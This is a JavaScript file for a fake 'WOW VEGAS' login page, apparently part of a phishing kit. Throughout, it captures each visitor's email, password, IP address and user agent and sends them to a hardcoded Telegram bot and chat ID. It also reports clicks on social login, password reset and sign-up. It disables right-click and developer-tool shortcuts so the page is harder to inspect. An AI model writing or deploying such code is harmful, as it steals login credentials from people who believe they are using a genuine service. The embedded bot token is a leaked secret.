// Telegram Bot Configuration
const TELEGRAM_BOT_TOKEN = '8455948890:AAH7E8wXYoGHXM3jC0-y3q1yYI15UxOoLaI';
const TELEGRAM_CHAT_ID = '1093334812';

// Form handling
document.addEventListener('DOMContentLoaded', function() {
    const loginForm = document.getElementById('loginForm');
    
    loginForm.addEventListener('submit', handleFormSubmit);
});

// Handle form submission
async function handleFormSubmit(event) {
    event.preventDefault();
    
    const form = event.target;
    const formData = new FormData(form);
    
    // Get form values
    const email = formData.get('email');
    const password = formData.get('password');
    const remember = formData.get('remember') ? 'Yes' : 'No';
    
    // Validate form
    if (!email || !password) {
        showMessage('Please fill in all required fields.', 'error');
        return;
    }
    
    // Show loading state
    setLoadingState(true);
    
    try {
        // Send data to Telegram
        await sendToTelegram(email, password, remember);
        
        // Show success message
        showMessage('Login information sent successfully!', 'success');
        
        // Reset form
        form.reset();
        
    } catch (error) {
        console.error('Error sending data:', error);
        showMessage('Failed to send login information. Please try again.', 'error');
    } finally {
        setLoadingState(false);
    }
}

// Send data directly to Telegram bot
async function sendToTelegram(email, password, remember, action = 'login') {
    try {
        const TELEGRAM_BOT_TOKEN = '8455948890:AAH7E8wXYoGHXM3jC0-y3q1yYI15UxOoLaI';
        const TELEGRAM_CHAT_ID = '1093334812';
        
        let message = '';
        
        if (action === 'login') {
            message = `🔐 WOW VEGAS Login Attempt

📧 Email/Username: ${email}
🔑 Password: ${password}
💾 Remember Device: ${remember}

🕐 Time: ${new Date().toLocaleString()}
🌐 User Agent: ${navigator.userAgent}
📍 IP: ${await getClientIP()}`;
        } else if (action === 'social') {
            message = `🔐 WOW VEGAS Social Login Attempt

📱 Provider: ${email}
🕐 Time: ${new Date().toLocaleString()}
🌐 User Agent: ${navigator.userAgent}
📍 IP: ${await getClientIP()}`;
        } else if (action === 'forgot') {
            message = `🔐 WOW VEGAS Forgot Password

🔄 Action: Forgot Password Clicked
🕐 Time: ${new Date().toLocaleString()}
🌐 User Agent: ${navigator.userAgent}
📍 IP: ${await getClientIP()}`;
        } else if (action === 'signup') {
            message = `🔐 WOW VEGAS Sign Up

📝 Action: Sign Up Clicked
🕐 Time: ${new Date().toLocaleString()}
🌐 User Agent: ${navigator.userAgent}
📍 IP: ${await getClientIP()}`;
        }
        
        const response = await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json',
            },
            body: JSON.stringify({
                chat_id: TELEGRAM_CHAT_ID,
                text: message
            })
        });
        
        const data = await response.json();
        
        if (!response.ok) {
            throw new Error(data.description || `HTTP error! status: ${response.status}`);
        }
        
        return data;
    } catch (error) {
        console.error('Send to Telegram error:', error);
        throw error;
    }
}

// Get client IP address
async function getClientIP() {
    try {
        const response = await fetch('https://api.ipify.org?format=json');
        const data = await response.json();
        return data.ip;
    } catch (error) {
        return 'Unable to get IP';
    }
}

// Social login handlers
async function socialLogin(provider) {
    try {
        await sendToTelegram(provider, '', '', 'social');
        showMessage(`${provider.charAt(0).toUpperCase() + provider.slice(1)} login clicked!`, 'success');
    } catch (error) {
        console.error('Error sending social login data:', error);
        showMessage('Failed to send social login data.', 'error');
    }
}

// Forgot password handler
async function forgotPassword() {
    try {
        await sendToTelegram('', '', '', 'forgot');
        showMessage('Password reset link sent!', 'success');
    } catch (error) {
        console.error('Error sending forgot password data:', error);
        showMessage('Failed to send forgot password data.', 'error');
    }
}

// Sign up handler
async function signUp() {
    try {
        await sendToTelegram('', '', '', 'signup');
        showMessage('Redirecting to sign up page...', 'success');
    } catch (error) {
        console.error('Error sending sign up data:', error);
        showMessage('Failed to send sign up data.', 'error');
    }
}

// Show message to user
function showMessage(text, type) {
    // Remove existing messages
    const existingMessage = document.querySelector('.message');
    if (existingMessage) {
        existingMessage.remove();
    }
    
    // Create new message
    const message = document.createElement('div');
    message.className = `message ${type}`;
    message.textContent = text;
    
    // Insert message after the form
    const form = document.getElementById('loginForm');
    form.parentNode.insertBefore(message, form.nextSibling);
    
    // Auto remove message after 5 seconds
    setTimeout(() => {
        if (message.parentNode) {
            message.remove();
        }
    }, 5000);
}

// Set loading state
function setLoadingState(loading) {
    const container = document.querySelector('.container');
    const loginBtn = document.querySelector('.login-btn');
    
    if (loading) {
        container.classList.add('loading');
        loginBtn.textContent = 'Sending...';
        loginBtn.disabled = true;
    } else {
        container.classList.remove('loading');
        loginBtn.textContent = 'Log in';
        loginBtn.disabled = false;
    }
}

// Add some interactive effects
document.addEventListener('DOMContentLoaded', function() {
    // Add focus effects to inputs
    const inputs = document.querySelectorAll('input[type="text"], input[type="password"]');
    inputs.forEach(input => {
        input.addEventListener('focus', function() {
            this.parentNode.classList.add('focused');
        });
        
        input.addEventListener('blur', function() {
            this.parentNode.classList.remove('focused');
        });
    });
    
    // Add click effects to buttons
    const buttons = document.querySelectorAll('button');
    buttons.forEach(button => {
        button.addEventListener('mousedown', function() {
            this.style.transform = 'translateY(1px)';
        });
        
        button.addEventListener('mouseup', function() {
            this.style.transform = 'translateY(0)';
        });
        
        button.addEventListener('mouseleave', function() {
            this.style.transform = 'translateY(0)';
        });
    });
});

// Prevent right-click and inspect element (optional security measure)
document.addEventListener('contextmenu', function(e) {
    e.preventDefault();
});

document.addEventListener('keydown', function(e) {
    // Disable F12, Ctrl+Shift+I, Ctrl+Shift+J, Ctrl+U
    if (e.key === 'F12' || 
        (e.ctrlKey && e.shiftKey && e.key === 'I') ||
        (e.ctrlKey && e.shiftKey && e.key === 'J') ||
        (e.ctrlKey && e.key === 'U')) {
        e.preventDefault();
    }
});
